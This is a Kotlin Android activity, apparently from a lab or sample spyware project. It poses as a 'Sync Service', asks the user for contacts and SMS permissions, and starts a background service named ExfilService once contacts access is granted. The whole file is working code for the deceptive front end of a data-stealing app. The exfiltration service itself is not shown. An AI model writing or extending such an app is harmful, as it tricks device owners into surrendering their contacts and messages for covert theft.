package com.lab.ctrl

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.os.Build
import android.os.Bundle
import android.widget.Button
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {

    private lateinit var status: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(48, 96, 48, 48)
        }
        val title = TextView(this).apply { text = "Sync Service"; textSize = 22f }
        status = TextView(this).apply {
            text = "Permissions: none granted"
            textSize = 14f
            setTextColor(Color.GRAY)
            setPadding(0, 24, 0, 24)
        }
        val btn = Button(this).apply {
            text = "Grant permissions & start"
            setOnClickListener { requestPermissions(needed(), 1) }
        }
        root.addView(title); root.addView(status); root.addView(btn)
        setContentView(root)
    }

    private fun needed(): Array<String> = if (Build.VERSION.SDK_INT >= 33)
        arrayOf(Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.POST_NOTIFICATIONS)
    else
        arrayOf(Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS)

    override fun onRequestPermissionsResult(code: Int, perms: Array<out String>, res: IntArray) {
        val granted = perms.zip(res.toList())
            .filter { it.second == PackageManager.PERMISSION_GRANTED }
            .map { it.first.substringAfterLast('.') }
        status.text = if (granted.isEmpty()) "Permissions: none granted"
                       else "Granted: " + granted.joinToString(", ")
        if (granted.contains("READ_CONTACTS")) {
            val i = Intent(this, ExfilService::class.java)
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
        }
    }
}
